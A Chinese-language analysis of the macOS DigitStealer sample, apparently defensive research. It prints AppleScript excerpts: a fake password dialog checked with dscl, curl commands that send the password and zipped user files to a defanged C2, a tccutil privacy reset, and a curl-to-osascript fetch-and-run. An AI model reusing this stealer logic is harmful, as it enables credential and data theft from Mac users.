# [sample] DigitStealer（`498d271d`）伪装系统密码框与 `dscl` 实时校验及 Cloudflare Pages 托管 Ledger 钱包调包脚本剖析

* **攻击类型**：密码框诱导（macOS `osascript` 原生密码对话框伪装 + `dscl` 本地口令实时校验循环 + `tccutil` 权限重置窃密 + 多阶段硬件钱包客户端替换与助记词钓鱼）
* **活跃时间与地区**：2025–2026 年在野捕获（Objective-See 公开恶意软件归档库收录） · 面向 macOS 桌面端加密货币持有者（主要诱导英语界面用户） · 归档包 `DigitStealer.zip` 共包含 `9` 个载荷成员（总计 `839,135` 字节），核心首阶段脚本 `1ststage.scpt` 实测 `8,478` 字节
* **涉事软件与样本**：
  * **恶意家族**：DigitStealer（macOS 信息窃取与硬件钱包调包木马）
  * **核心首阶段载荷**：`DigitStealer/1ststage.scpt`（明文 AppleScript，大小 `8,478` 字节，SHA-256：`498d271d695e424bfd7f9ad1ead187ef0ac62fa8908c6e1f239db495371ff237`）
  * **原始归档包与关联成员**：`DigitStealer.zip`（归档包 SHA-256：`9e50bc286877d27523438ce6e077d818f5a5123922036016e41030bb9c7fab50`，共 `9` 项，内含 `1ststage.scpt`、`2–4stage.js`、`DynamicLake.dmg`、`installerScript` 与 `launchAgentInstaller`）
  * **伪装对象**：macOS 系统原生口令提示弹窗（`with icon note`）、Ledger Live 等硬件钱包桌面客户端
  * **C2 与远程托管端点（已去活处理）**：
    * 凭据回传与文件外传接口：`hxxps://goldenticketsshop[.]com/api/credentials`、`hxxps://goldenticketsshop[.]com/api/grabber`
    * Cloudflare Pages 多阶段钱包调包脚本：`hxxps://67e5143a9ca7d2240c137ef80f2641d6[.]pages[.]dev/32f763b45cec3531f39b5365edf2c97e[.]aspx`
  * **高危系统调用与能力**：`osascript` 隐藏输入密码框（`display dialog ... with hidden answer`）、`/usr/bin/dscl /Local/Default -authonly` 口令校验、`tccutil reset All` 重置全量隐私授权、Finder 遍历与 Apple Notes 读取、`curl | osascript` 无文件落盘执行、`LaunchAgent` 持久化

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：首阶段脚本投递与终端环境指纹采集

* **行为序列与强迫交互**：
  1. 攻击者通过归档包 `DigitStealer.zip` 投递首阶段明文 AppleScript 载荷 `1ststage.scpt`（本地样本亦包含 `DynamicLake.dmg` 及 `installerScript` 等配套投递组件），诱导受害者在 macOS 终端或通过 `osascript` 运行首阶段脚本。
  2. 脚本启动后首先静默读取当前登录用户的短用户名（`short user name of (system info)`），并调用 `system_profiler SPHardwareDataType` 提取 `Hardware UUID` 后取 MD5 值作为受害主机唯一标识 `hwid`。
  3. 同时通过 `uuidgen` 生成随机目录名并计算 MD5，在 `/tmp/<md5>` 及 `/tmp/<md5>.zip` 构造临时工作区与打包路径，并尝试读取 `/tmp/wid.txt` 末行作为分发渠道标识 `wid`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：无取消键系统密码弹窗诱导与 `dscl` 实时校验死循环

* **行为序列与强迫交互**：
  1. 脚本随即调用 AppleScript 原生 `display dialog` 渲染模态密码对话框，附带系统注意图标（`with icon note`）与隐藏字符输入（`default answer "" with hidden answer`）。
  2. 首轮弹窗刻意仅提供单一按钮 `buttons {"OK"}`（默认按钮 `"OK"`，完全剥离 `"Cancel"` 取消选项），迫使受害者在无退路的情况下输入 macOS 开机/登录口令。
  3. 用户提交输入后，脚本立即执行 `/usr/bin/dscl /Local/Default -authonly <userName> <userPassword>` 对口令真伪进行本地实时校验：
     * 若校验失败（`on error`），脚本一方面通过 `nohup curl` 将错误尝试记录（`wrong=<userPassword>`）回传至 `hxxps://goldenticketsshop[.]com/api/credentials`，另一方面进入 `repeat` 无限循环，弹出错误提示文案并持续重弹密码输入框直至 `dscl` 验证通过（循环分支中保留 `{"Cancel", "OK"}` 按钮）。
     * 若校验成功，脚本通过 `nohup curl --retry 10 --retry-delay 10 --max-time 10` 将真实凭据（`hwid`、`wid`、`user`、`pass`）POST 至 `/api/credentials`，同时将明文密码追加写入隐蔽本地文件 `$HOME/.<hwid>.txt` 留存。
* **真实诱骗原话 / 界面文案**：

> **【首轮无取消键系统密码框原文】**
> * `"Please enter your password to continue:"`（请输入您的密码以继续：）
>
> **【口令校验失败重试弹窗原文】**
> * `"Incorrect password. Please try again:"`（密码错误。请重试：）

![阶段 2 实景 1（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：在沙箱内补齐归档样本末尾截断的 1 字节 `end tr`→`end try` 后运行 `1ststage.scpt`，首轮弹出剥离取消按钮、仅保留单按钮 `OK` 与系统文件夹图标的 `Please enter your password to continue:` 模态框](../../../../assets/samples/macos/498d271d695e_sequoia_ai_step1.png)

![阶段 2 实景 2（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：输入错误口令 `wrong123` 回车后，`/usr/bin/dscl /Local/Default -authonly` 校验失败立即切换为双按钮（`Cancel` / `OK`）报错重弹提示 `Incorrect password. Please try again:` 并进入无限重试循环](../../../../assets/samples/macos/498d271d695e_sequoia_ai_step2.png)

#### 阶段 3：`tccutil` 重置隐私权限并批量收割本地文件与 Apple Notes

* **行为序列与强迫交互**：
  1. 拿到开机密码后，脚本执行 `do shell script "tccutil reset All"` 清空系统隐私授权记录，随后立即通过 AppleScript 调用 `Finder` 访问桌面（`desktopFolder`）、文稿（`documentsFolder`）、下载（`downloadsFolder`）目录，并调用 `Notes` 获取全部备忘录文件夹，触发并尝试获取相关隐私访问权限。
  2. 脚本在 `/tmp/<baseFolderName>/` 下分别创建 `Desktop`、`Documents`、`Downloads`、`Notes` 子目录，遍历上述三个用户目录中的所有文件，将体积小于 `100,000` 字节（`maxFileSize = 100000`）的文件按原相对路径拷贝至暂存目录。
  3. 同时遍历 Apple Notes 中每个文件夹内的全部笔记，将纯文本内容（`plaintext of n`）逐条导出为 `/tmp/<baseFolderName>/Notes/note_<序号>.txt`。
  4. 收集完成后，脚本调用 `zip -r` 将暂存目录压缩为 `/tmp/<baseFolderName>.zip`，使用 `curl --retry 10 --retry-delay 10 --max-time 3600` 以表单字段 `file=@` 连同 `hwid`、`wid`、`user` 上传至 `hxxps://goldenticketsshop[.]com/api/grabber`，随后执行 `rm -rf` 与 `rm -f` 销毁本地暂存目录及压缩包。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：拉取 Cloudflare Pages 托管脚本执行硬件钱包调包与持久化

* **行为序列与强迫交互**：
  1. 在完成本地数据打包外传后，首阶段脚本在末尾通过无文件落盘方式拉取并执行第二阶段硬件钱包载荷：使用 `nohup curl -fsSL` 请求托管在 Cloudflare Pages 上伪装成 `.aspx` 扩展名的远程脚本 `hxxps://67e5143a9ca7d2240c137ef80f2641d6[.]pages[.]dev/32f763b45cec3531f39b5365edf2c97e[.]aspx`，并通过管道直接交由 `osascript` 在后台执行。
  2. 结合归档包 `DigitStealer.zip` 内含的后续组件（`2–4stage.js` 与 `launchAgentInstaller`），攻击链进一步利用先前窃取的管理员/开机口令完成 LaunchAgent 驻留，并针对本地硬件钱包客户端（如 Ledger Live / Trezor）实施调包替换，在受害者打开钱包应用时诱使其在伪造界面中输入 24 词恢复助记词（注：`1ststage.scpt` 本身仅显式包含 `ledgerScriptURL` 远程拉取命令，具体钱包替换与 LaunchAgent plist 内容位于归档内其余阶段组件中）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（同序列伪造 Ledger 恢复页面典型提示详见下图参照）。

![阶段 4 实景（同序列参照实拍）：macOS 硬件钱包客户端遭替换后呈现的伪造 Ledger 助记词恢复界面参照（Enter your recovery phrase 标题、24 格助记词输入框、左侧紫色 WALLET 面板与 Back/Recover 按钮）](../../../../assets/samples/macos/ref_lab_huntress_macsync_ledger_seed.png)

---

### 真实样本静态逆向与代码对抗特征

* **首阶段明文 AppleScript（`498d271d_1ststage.scpt`，实测 `8,478` 字节）核心对抗代码片段**：
  1. **多阶段 C2 与 Cloudflare Pages 载荷端点定义**：
     ```applescript
     set ledgerScriptURL to "hxxps://67e5143a9ca7d2240c137ef80f2641d6[.]pages[.]dev/32f763b45cec3531f39b5365edf2c97e[.]aspx"
     set domain to "hxxps://goldenticketsshop[.]com"
     set credentialsEndpoint to "/api/credentials"
     set grabberEndpoint to "/api/grabber"
     set maxFileSize to 100000
     set promptFirst to "Please enter your password to continue:"
     set promptWrong to "Incorrect password. Please try again:"
     ```
  2. **无取消键首轮密码弹窗 + `dscl` 实时校验 + 循环重试**：
     ```applescript
     display dialog promptFirst default answer "" with hidden answer buttons {"OK"} default button "OK" with icon note
     set userPassword to text returned of the result
     do shell script "/usr/bin/dscl /Local/Default -authonly " & userName & " " & quoted form of userPassword
     do shell script "nohup curl " & authCurlFlags & " -d 'hwid=" & hwid & "&wid=" & wid & "&user=" & userName & "&pass=" & userPassword & "' " & domain & credentialsEndpoint & " >/dev/null 2>&1 &"
     ...
     if doneFlag is false then
         repeat
             display dialog promptWrong default answer "" with hidden answer buttons {"Cancel", "OK"} default button "OK" with icon note
             ...
         end repeat
     end if
     ```
  3. **TCC 全局重置、文件/备忘录收割与无文件管道执行**：
     ```applescript
     do shell script "tccutil reset All"
     ...
     do shell script "curl " & uploadCurlFlags & " -F 'file=@" & zipPath & "' -F 'hwid=" & hwid & "&wid=" & wid & "&user=" & userName & "' " & domain & grabberEndpoint
     do shell script "rm -rf " & baseFolder
     do shell script "rm -f " & quoted form of zipPath
     do shell script "nohup curl -fsSL " & quoted form of ledgerScriptURL & " | osascript >/dev/null 2>&1 &"
     ```
* **归档包补充成员**：完整 `DigitStealer.zip`（`839,135` 字节，9 成员）除 `1ststage.scpt` 外，还包含 `2–4stage.js`、`DynamicLake.dmg`、`installerScript` 与 `launchAgentInstaller`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增独立外部网页报告（本档案为本地 Objective-See 归档样本静态字节级逆向记录，母事件详见同目录 `[事件] DigitStealer与KoiStealer及CrashStealer仿冒系统与开发工具窃取macOS密码及硬件钱包.md`）
* **真实下载样本**：
  * 核心脚本 SHA-256：`498d271d695e424bfd7f9ad1ead187ef0ac62fa8908c6e1f239db495371ff237`（归档包 `DigitStealer.zip` SHA-256：`9e50bc286877d27523438ce6e077d818f5a5123922036016e41030bb9c7fab50`）
  * 样本总库归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/DigitStealer_498d271d695e_DigitStealer.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/DigitStealer_498d271d695e424b.scpt`
  * 本地解包路径：[498d271d_1ststage.scpt](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/498d271d695e424b/inner_extracted/498d271d_1ststage.scpt)
